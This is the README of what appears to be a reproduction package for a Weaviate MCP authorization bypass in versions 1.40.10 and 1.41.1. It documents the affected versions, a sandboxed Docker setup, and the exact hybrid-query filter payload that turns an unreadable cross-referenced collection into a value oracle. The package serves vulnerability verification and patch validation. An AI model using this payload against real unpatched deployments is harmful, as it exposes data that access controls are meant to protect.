# Weaviate MCP hybrid cross-reference authorization bypass

A restricted principal that may read one collection can make the MCP
`weaviate-query-hybrid` tool filter that collection through a cross-reference
and use the referenced collection — which it may **not** read — as a boolean
oracle. Weaviate 1.41.1 authorizes only the root collection. Weaviate 1.41.2
(via `authorizeFilterClasses`) also requires `read_data` on every class on the
filter path.

- **Product:** Weaviate (`weaviate/weaviate`)
- **Upstream license:** BSD-3-Clause
- **Affected:** `v1.40.10`, `v1.41.1` (same fix backported to both branches)
- **Fixed:** `v1.40.11`, `v1.41.2`
- **Fix commit:** `4d9dec4af5e674f6bc73bf304f35954f6d3173c4`
  (`mcp: require read_data on every collection a hybrid filter path crosses`)
- **Class:** authorization bypass / cross-collection data exposure (oracle)
- **CVE / GHSA:** none assigned at the time of writing; the v1.41.2 release
  notes list the fix but no advisory was published.
- **Tested pair:** `1.41.1` vulnerable → `1.41.2` fixed

## Reproduce

Requirements: Docker with Compose v2 and `python3` on the host (only to parse
the probe output; the probe itself runs in a container).

```sh
./verify.sh          # human-readable log + result.json, exits non-zero on FAIL
./verify.sh --json   # emit only result.json
```

The run pulls the two pinned Weaviate images, starts them on an internal
compose network (`internal: true`, no external egress; no published ports,
volumes or host mounts), seeds identical schema/data/roles as admin, then calls
the MCP tool as a restricted user.  Both target images and the probe base are
pinned by digest; every container runs read-only with `cap_drop: ALL`,
`no-new-privileges`, tmpfs for writable paths and explicit memory/CPU/PID
limits.

Expected:

```text
[+] PASS: vulnerable 1.41.1 leaks a referenced collection through an MCP hybrid filter; fixed 1.41.2 denies it
```

Captured runs are in [`expected/vulnerable.txt`](expected/vulnerable.txt),
[`expected/fixed.txt`](expected/fixed.txt) and
[`expected/run.txt`](expected/run.txt). Object UUIDs in those logs are
per-run and are not part of `result.json` or its `evidence_digest`.

## Scenario

As admin, create `MCPFilterAuthor(name)` and
`MCPFilterMovie(title, hasAuthor -> MCPFilterAuthor)`, then insert:

| Movie | Author |
|---|---|
| Dune | Frank Herbert |
| Other Film | Alice Smith |

Create role `movie-reader` with `read_mcp`, `read_collections: *`, and
`read_data` on **MCPFilterMovie only**; assign it to `viewer`. The viewer can
read Movies but is explicitly denied direct reads on Authors:

```text
direct_author  is_error=True  forbidden ... read_data ... MCPFilterAuthor
```

The bypass is a hybrid query on Movies whose filter path crosses the reference:

```json
{
  "query": "Dune",
  "collection_name": "MCPFilterMovie",
  "alpha": 0,
  "return_properties": ["title"],
  "filters": {
    "path": ["hasAuthor", "MCPFilterAuthor", "name"],
    "operator": "Equal",
    "valueText": "Frank Herbert"
  }
}
```

- **1.41.1:** allowed, returns `Dune`. Changing `valueText` to `Alice Smith`
  returns no results. The unreadable Author collection is now a value oracle.
- **1.41.2:** `isError=true`, `forbidden ... read_data ... MCPFilterAuthor`,
  for both filter values.

Control requests keep the result honest: the same viewer may run the hybrid
query without a filter and with a plain property filter on `title` in both
builds. The delta is specifically the cross-reference path authorization.

## Files

| File | Purpose |
|---|---|
| `docker-compose.yml` | digest-pinned Weaviate 1.41.1 / 1.41.2 + probe client, internal network, resource limits and hardening |
| `Dockerfile` | minimal `python:3.12` probe client |
| `poc.py` | seeds both nodes, creates/assigns the restricted role, drives MCP |
| `verify.sh` | orchestrates the pair, asserts the delta, writes `result.json` |
| `fix-mcp-hybrid-authz.patch` | upstream `v1.41.1..v1.41.2` fix for `hybrid.go` |
| `analysis.md` | root cause, reachability, impact, limitations |
| `result.json` | machine observations (`verify.sh` output) |
| `poc.json` | feed manifest (schema v1.1) |
| `enrichment.json` | stealth/patch/reachability record |
| `x_post.txt` | <=255 character summary |
| `job.json` | resumable work state |

## Result shape

`result.json` records, for each build: the two allowed controls, the direct
Author denial, whether the cross-reference hit leaked `Dune`, whether the
cross-reference miss was blocked, and a `sha256` `evidence_digest` over the
normalized booleans. The digest is stable across repeated runs; no timestamps
or ephemeral UUIDs are included.
